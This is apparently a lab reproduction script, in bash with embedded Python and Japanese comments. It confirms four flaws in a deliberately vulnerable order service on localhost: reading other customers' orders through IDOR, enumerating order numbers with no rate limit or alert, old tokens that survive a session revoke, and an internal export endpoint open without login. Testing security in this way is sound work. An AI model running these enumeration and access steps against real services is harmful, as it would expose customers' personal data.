#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、4つの層の欠落がそれぞれ再現することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。架空データだけを使い、127.0.0.1 の自分のラボにだけ送る。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23120}"
DIRECT_PORT="${LAB_DIRECT_PORT:-23121}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-mobile-order-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# 各段の Python が共通で使う HTTP の小道具（標準ライブラリだけ）
cat > "$TMP_DIR/labhttp.py" <<'PY'
import json
import sys
import urllib.error
import urllib.request

BASE = sys.argv[1]


def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)


def call(method, path, token=None, body=None, base=None):
    data = None
    req = urllib.request.Request((base or BASE) + path, method=method)
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, data=data, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # 接続できない・時間切れを「拒否された」と数えない
        fail(f"{method} {path}: request error {type(e).__name__}: {e}")


def jbody(status, text, want_status, label):
    if status != want_status:
        fail(f"{label}: expected HTTP {want_status}, got {status} body={text[:200]}")
    try:
        return json.loads(text)
    except ValueError:
        fail(f"{label}: response is not JSON: {text[:200]}")


def login(email, password):
    st, text = call("POST", "/api/login", body={"email": email, "password": password})
    d = jbody(st, text, 200, f"login {email}")
    tok = d.get("token")
    if not isinstance(tok, str) or not tok:
        fail(f"login {email}: token missing")
    return tok
PY
export PYTHONPATH="$TMP_DIR"

psql_value() {
  local out
  out="$(docker compose exec -T db psql -U postgres -d lab_order -t -A -c "$1")"
  if ! [[ "$out" =~ ^[0-9]+$ ]]; then
    echo "FAIL: unexpected psql output for [$1]: $out" >&2
    exit 1
  fi
  echo "$out"
}

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-mobile-order-lab" and d.get("orders_seeded")==12 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Layer 1: a logged-in customer reads other customers' and guest orders by order number ==="
python3 - "$BASE_URL" <<'PY'
from labhttp import call, fail, jbody, login

tok = login("taro.yamada@example.invalid", "demo-pass-yamada")
own = jbody(*call("GET", "/api/orders/1001", tok), 200, "own order 1001")["order"]
if own.get("customer_name") != "山田 太郎":
    fail(f"own order 1001 has unexpected customer {own.get('customer_name')}")

other = jbody(*call("GET", "/api/orders/1002", tok), 200, "other member order 1002")["order"]
if other.get("customer_name") != "佐藤 花子" or other.get("customer_phone") != "090-0000-0012" or not other.get("order_memo"):
    fail(f"order 1002 did not expose another member's data: {other}")

guest = jbody(*call("GET", "/api/orders/1005", tok), 200, "guest order 1005")["order"]
if guest.get("customer_name") != "田中 次郎" or guest.get("is_guest_order") is not True:
    fail(f"order 1005 did not expose guest order data: {guest}")

print("REPRODUCED [1]: customer 山田 read order 1002 (佐藤 花子, phone, memo) and guest order 1005 (田中 次郎).")
PY

echo "=== [2] Layer 2: one account enumerates order numbers without being noticed or stopped ==="
alerts_before="$(psql_value "SELECT count(*) FROM security_alerts;")"
python3 - "$BASE_URL" <<'PY'
import json
import secrets
from labhttp import call, fail, jbody, login

run = secrets.token_hex(4)
email = f"enum-{run}@example.invalid"
password = f"demo-pass-{run}"
body = {"email": email, "password": password, "display_name": f"演習用アカウント {run}"}
jbody(*call("POST", "/api/signup", body=body), 201, "signup")
tok = login(email, password)

leaked = {}
statuses = []
for oid in range(1001, 1031):
    st, text = call("GET", f"/api/orders/{oid}", tok)
    statuses.append(st)
    if st == 429:
        fail(f"order {oid}: got 429 (enumeration was stopped) - main should not stop it")
    if st == 200:
        leaked[oid] = json.loads(text)["order"]["customer_name"]

if sorted(leaked) != list(range(1001, 1013)):
    fail(f"expected all 12 seeded orders to be readable, got {sorted(leaked)}")
if statuses.count(404) != 18:
    fail(f"expected 18 x 404 for non-existent order numbers, got {statuses}")
names = sorted(set(leaked.values()))
print(f"REPRODUCED [2]: a fresh account pulled 30 order numbers in a row; 12 orders / {len(names)} people ({', '.join(names)}) with no 429.")
PY
alerts_after="$(psql_value "SELECT count(*) FROM security_alerts;")"
if [[ "$alerts_after" != "$alerts_before" ]]; then
  echo "FAIL: security_alerts changed ($alerts_before -> $alerts_after); main should not raise alerts" >&2
  exit 1
fi
echo "REPRODUCED [2]: security_alerts stayed at ${alerts_after} rows (nobody was notified)."

echo "=== [3] Layer 3: 'log out everyone' clears sessions but issued tokens keep working ==="
python3 - "$BASE_URL" > "$TMP_DIR/sato_token.txt" <<'PY'
from labhttp import call, jbody, login
tok = login("hanako.sato@example.invalid", "demo-pass-sato")
jbody(*call("GET", "/api/me/orders", tok), 200, "sato before revoke")
print(tok)
PY
revoke_out="$(docker compose exec -T api python3 ops.py revoke-all-sessions)"
echo "ops: ${revoke_out}"
python3 - "$BASE_URL" "$revoke_out" "$(cat "$TMP_DIR/sato_token.txt")" <<'PY'
import json
import sys
from labhttp import call, fail, jbody

out = json.loads(sys.argv[2])
if out.get("action") != "revoke-all-sessions" or not isinstance(out.get("revoked"), int) or out["revoked"] < 1:
    fail(f"unexpected ops output {out}")
tok = sys.argv[3]
d = jbody(*call("GET", "/api/me/orders", tok), 200, "old token after revoke")
ids = [o["order_id"] for o in d["orders"]]
if ids != [1002, 1007, 1012]:
    fail(f"old token returned unexpected orders {ids}")
o = jbody(*call("GET", "/api/orders/1002", tok), 200, "old token order detail")["order"]
if o.get("customer_phone") != "090-0000-0012":
    fail("old token order detail mismatch")
print(f"REPRODUCED [3]: revoke-all-sessions removed {out['revoked']} sessions, but the old token still read orders {ids}.")
PY
sessions_left="$(psql_value "SELECT count(*) FROM portal_sessions;")"
if [[ "$sessions_left" != "0" ]]; then
  echo "FAIL: portal_sessions should be empty right after revoke, got ${sessions_left}" >&2
  exit 1
fi

echo "=== [4] Layer 4: the internal export API is reachable from the outside entrance and the direct port ==="
python3 - "$BASE_URL" "http://127.0.0.1:${DIRECT_PORT}" <<'PY'
import sys
from labhttp import call, fail, jbody

d = jbody(*call("GET", "/internal/export/orders"), 200, "gateway /internal/export/orders")
names = {o.get("customer_name") for o in d.get("orders", [])}
if d.get("count") != 12 or not {"田中 次郎", "伊藤 さくら", "渡辺 健", "山田 太郎"} <= names:
    fail(f"internal export did not return all orders: count={d.get('count')} names={names}")
r = jbody(*call("GET", "/ready", base=sys.argv[2]), 200, "direct port /ready")
if r.get("service") != "jusnity-mobile-order-lab":
    fail(f"direct port answered with another service: {r}")
x = jbody(*call("GET", "/internal/export/orders", base=sys.argv[2]), 200, "direct port export")
if x.get("count") != 12:
    fail("direct port export count mismatch")
print("REPRODUCED [4]: without any login, /internal/export/orders returned 12 orders via the gateway and via the direct API port.")
PY

echo "ALL REPRODUCTION CHECKS PASSED"
